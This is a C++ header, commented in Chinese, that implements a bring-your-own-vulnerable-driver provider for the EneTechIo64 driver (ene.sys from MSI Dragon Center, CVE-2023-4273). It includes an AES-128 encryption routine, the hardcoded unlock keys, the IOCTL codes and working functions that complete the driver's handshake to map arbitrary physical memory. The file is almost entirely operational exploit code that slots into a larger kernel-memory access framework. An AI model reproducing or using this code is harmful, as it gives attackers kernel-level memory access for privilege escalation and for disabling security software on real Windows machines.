// EneTechIo.h - EneTechIo64 BYOVD provider（物理内存映射型）
//
// EneTechIo64（MSI Dragon Center 的 ene.sys，CVE-2023-4273）是「物理内存映射」型
// 漏洞驱动，属于 WinIo 代码衍生。与 AsIO2/AsIO3 共享 page walk + CR3 提取骨架
// （见 WinIoPhysMapBase.h），本文件只实现 EneTechIo 特有的 AES-128 握手 + Map/Unmap。
//
// 参考 KDU：winio.cpp（(C) AUTHORS）
// 驱动文件：resources/EneTechIo64.sys（由用户从 MSI Dragon Center 提取 ene.sys）
#pragma once

#include "WinIoPhysMapBase.h"

namespace receipt {

// ============ AES-128-ECB 加密（仅握手需要加密，取自 tiny-AES-C 加密路径） ============
namespace ene_aes {

static const uint8_t kSbox[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16 };

static const uint8_t kRcon[11] = {
    0x8d,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36 };

// AES-128：Nk=4, Nr=10, Nb=4
#define ENE_AES_NK 4
#define ENE_AES_NR 10
#define ENE_AES_NB 4

typedef uint8_t ene_state_t[4][4];

struct Ctx {
    uint8_t RoundKey[176];  // AES-128 keyExpSize
};

inline void KeyExpansion(uint8_t* RoundKey, const uint8_t* Key) {
    unsigned i, j, k;
    uint8_t tempa[4];
    for (i = 0; i < ENE_AES_NK; ++i) {
        RoundKey[(i * 4) + 0] = Key[(i * 4) + 0];
        RoundKey[(i * 4) + 1] = Key[(i * 4) + 1];
        RoundKey[(i * 4) + 2] = Key[(i * 4) + 2];
        RoundKey[(i * 4) + 3] = Key[(i * 4) + 3];
    }
    for (i = ENE_AES_NK; i < ENE_AES_NB * (ENE_AES_NR + 1); ++i) {
        k = (i - 1) * 4;
        tempa[0] = RoundKey[k + 0];
        tempa[1] = RoundKey[k + 1];
        tempa[2] = RoundKey[k + 2];
        tempa[3] = RoundKey[k + 3];
        if (i % ENE_AES_NK == 0) {
            const uint8_t u8tmp = tempa[0];
            tempa[0] = tempa[1];
            tempa[1] = tempa[2];
            tempa[2] = tempa[3];
            tempa[3] = u8tmp;
            tempa[0] = kSbox[tempa[0]];
            tempa[1] = kSbox[tempa[1]];
            tempa[2] = kSbox[tempa[2]];
            tempa[3] = kSbox[tempa[3]];
            tempa[0] ^= kRcon[i / ENE_AES_NK];
        }
        j = i * 4; k = (i - ENE_AES_NK) * 4;
        RoundKey[j + 0] = RoundKey[k + 0] ^ tempa[0];
        RoundKey[j + 1] = RoundKey[k + 1] ^ tempa[1];
        RoundKey[j + 2] = RoundKey[k + 2] ^ tempa[2];
        RoundKey[j + 3] = RoundKey[k + 3] ^ tempa[3];
    }
}

inline void init_ctx(Ctx* ctx, const uint8_t* key) {
    KeyExpansion(ctx->RoundKey, key);
}

inline void AddRoundKey(uint8_t round, ene_state_t* state, const uint8_t* RoundKey) {
    for (uint8_t i = 0; i < 4; ++i)
        for (uint8_t j = 0; j < 4; ++j)
            (*state)[i][j] ^= RoundKey[(round * ENE_AES_NB * 4) + (i * ENE_AES_NB) + j];
}

inline void SubBytes(ene_state_t* state) {
    for (uint8_t i = 0; i < 4; ++i)
        for (uint8_t j = 0; j < 4; ++j)
            (*state)[j][i] = kSbox[(*state)[j][i]];
}

inline void ShiftRows(ene_state_t* state) {
    uint8_t temp;
    temp           = (*state)[0][1];
    (*state)[0][1] = (*state)[1][1];
    (*state)[1][1] = (*state)[2][1];
    (*state)[2][1] = (*state)[3][1];
    (*state)[3][1] = temp;

    temp           = (*state)[0][2];
    (*state)[0][2] = (*state)[2][2];
    (*state)[2][2] = temp;
    temp           = (*state)[1][2];
    (*state)[1][2] = (*state)[3][2];
    (*state)[3][2] = temp;

    temp           = (*state)[0][3];
    (*state)[0][3] = (*state)[3][3];
    (*state)[3][3] = (*state)[2][3];
    (*state)[2][3] = (*state)[1][3];
    (*state)[1][3] = temp;
}

inline uint8_t xtime(uint8_t x) {
    return (uint8_t)((x << 1) ^ (((x >> 7) & 1) * 0x1b));
}

inline void MixColumns(ene_state_t* state) {
    uint8_t i, Tmp, Tm, t;
    for (i = 0; i < 4; ++i) {
        t   = (*state)[i][0];
        Tmp = (*state)[i][0] ^ (*state)[i][1] ^ (*state)[i][2] ^ (*state)[i][3];
        Tm  = (*state)[i][0] ^ (*state)[i][1]; Tm = xtime(Tm); (*state)[i][0] ^= Tm ^ Tmp;
        Tm  = (*state)[i][1] ^ (*state)[i][2]; Tm = xtime(Tm); (*state)[i][1] ^= Tm ^ Tmp;
        Tm  = (*state)[i][2] ^ (*state)[i][3]; Tm = xtime(Tm); (*state)[i][2] ^= Tm ^ Tmp;
        Tm  = (*state)[i][3] ^ t;              Tm = xtime(Tm); (*state)[i][3] ^= Tm ^ Tmp;
    }
}

inline void Cipher(ene_state_t* state, const uint8_t* RoundKey) {
    uint8_t round = 0;
    AddRoundKey(0, state, RoundKey);
    for (round = 1; round < ENE_AES_NR; ++round) {
        SubBytes(state);
        ShiftRows(state);
        MixColumns(state);
        AddRoundKey(round, state, RoundKey);
    }
    SubBytes(state);
    ShiftRows(state);
    AddRoundKey(ENE_AES_NR, state, RoundKey);
}

inline void ecb_encrypt(const Ctx* ctx, uint8_t* buf) {
    Cipher((ene_state_t*)buf, ctx->RoundKey);
}

} // namespace ene_aes


// ============ EneTechIo64 Provider ============
struct EneTechIoProvider : WinIoPhysMapBase {
    const wchar_t* name() const override { return L"EneTechIo64 (ene.sys)"; }
    // KDU 确认：Dragon Center 版设备名 \\.\EneTechIo64；旧版 \\.\EneTechIo
    const wchar_t* devicePaths() const override { return L"\\\\.\\EneTechIo64\0\\\\.\\EneTechIo\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2023-4273"; }
    const wchar_t* description() const override { return L"CVE-2023-4273 · 物理内存映射 + 虚拟地址翻译（page walk）· 通用平台 · 内嵌"; }

    static constexpr uint32_t IOCTL_MAP   = 0x80102040;  // IOCTL_WINIO_MAP_USER_PHYSICAL_MEMORY
    static constexpr uint32_t IOCTL_UNMAP = 0x80102044;  // IOCTL_WINIO_UNMAP_USER_PHYSICAL_MEMORY

    // EneTechIo 两个变体的 AES-128 解锁 key（小端存储，cast 成 16 字节）
    // key1: "ENTECHNOLOGY..."（EneTechIo 旧版）；key2: Dragon Center 版
    static constexpr uint32_t kKey1[4] = { 0x54454E45, 0x4E484345, 0x474F4C4F, 0x434E4959 };
    static constexpr uint32_t kKey2[4] = { 0x9984FD3E, 0x070683A8, 0xBD444418, 0x05E10D83 };

    // EneTechIo 增强版 Map 请求（requestor check），自然对齐 sizeof=56
    struct WinioPhysMemInfoEx {
        uint64_t CommitSize;
        uint64_t BusAddress;
        void*    SectionHandle;
        void*    BaseAddress;
        void*    ReferencedObject;
        uint8_t  EncryptedKey[16];
    };

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"EneTechIo64.sys");
        if (bytes.empty()) { err = L"未找到 EneTechIo64.sys（MSI Dragon Center 的 ene.sys）"; return false; }
        err.clear();
        return true;
    }

    static uint32_t UnixTimeSeconds() {
        FILETIME ft;
        GetSystemTimeAsFileTime(&ft);
        ULARGE_INTEGER li;
        li.LowPart = ft.dwLowDateTime;
        li.HighPart = ft.dwHighDateTime;
        return (uint32_t)((li.QuadPart - 116444736000000000ULL) / 10000000ULL);
    }

    // Map 物理内存：AES 握手 + IOCTL，先 key2（Dragon Center）后 key1（旧版）
    void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) override {
        *section = nullptr;
        *refObj = nullptr;
        for (int ki = 0; ki < 2; ki++) {
            const uint32_t* key = (ki == 0) ? kKey2 : kKey1;
            ene_aes::Ctx ctx;
            WinioPhysMemInfoEx req{};
            ene_aes::init_ctx(&ctx, reinterpret_cast<const uint8_t*>(key));

            req.CommitSize = size;
            req.BusAddress = pa;
            uint32_t seconds = UnixTimeSeconds();
            memcpy(req.EncryptedKey, &seconds, 4);
            ene_aes::ecb_encrypt(&ctx, req.EncryptedKey);

            DWORD ret = 0;
            if (DeviceIoControl(device_, IOCTL_MAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr)) {
                *section = static_cast<HANDLE>(req.SectionHandle);
                *refObj = req.ReferencedObject;
                return req.BaseAddress;
            }
        }
        return nullptr;
    }

    void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) override {
        for (int ki = 0; ki < 2; ki++) {
            const uint32_t* key = (ki == 0) ? kKey2 : kKey1;
            ene_aes::Ctx ctx;
            WinioPhysMemInfoEx req{};
            ene_aes::init_ctx(&ctx, reinterpret_cast<const uint8_t*>(key));

            req.BaseAddress = mapped;
            req.SectionHandle = section;
            req.ReferencedObject = refObj;
            uint32_t seconds = UnixTimeSeconds();
            memcpy(req.EncryptedKey, &seconds, 4);
            ene_aes::ecb_encrypt(&ctx, req.EncryptedKey);

            DWORD ret = 0;
            if (DeviceIoControl(device_, IOCTL_UNMAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
                return;
        }
    }
};

} // namespace receipt
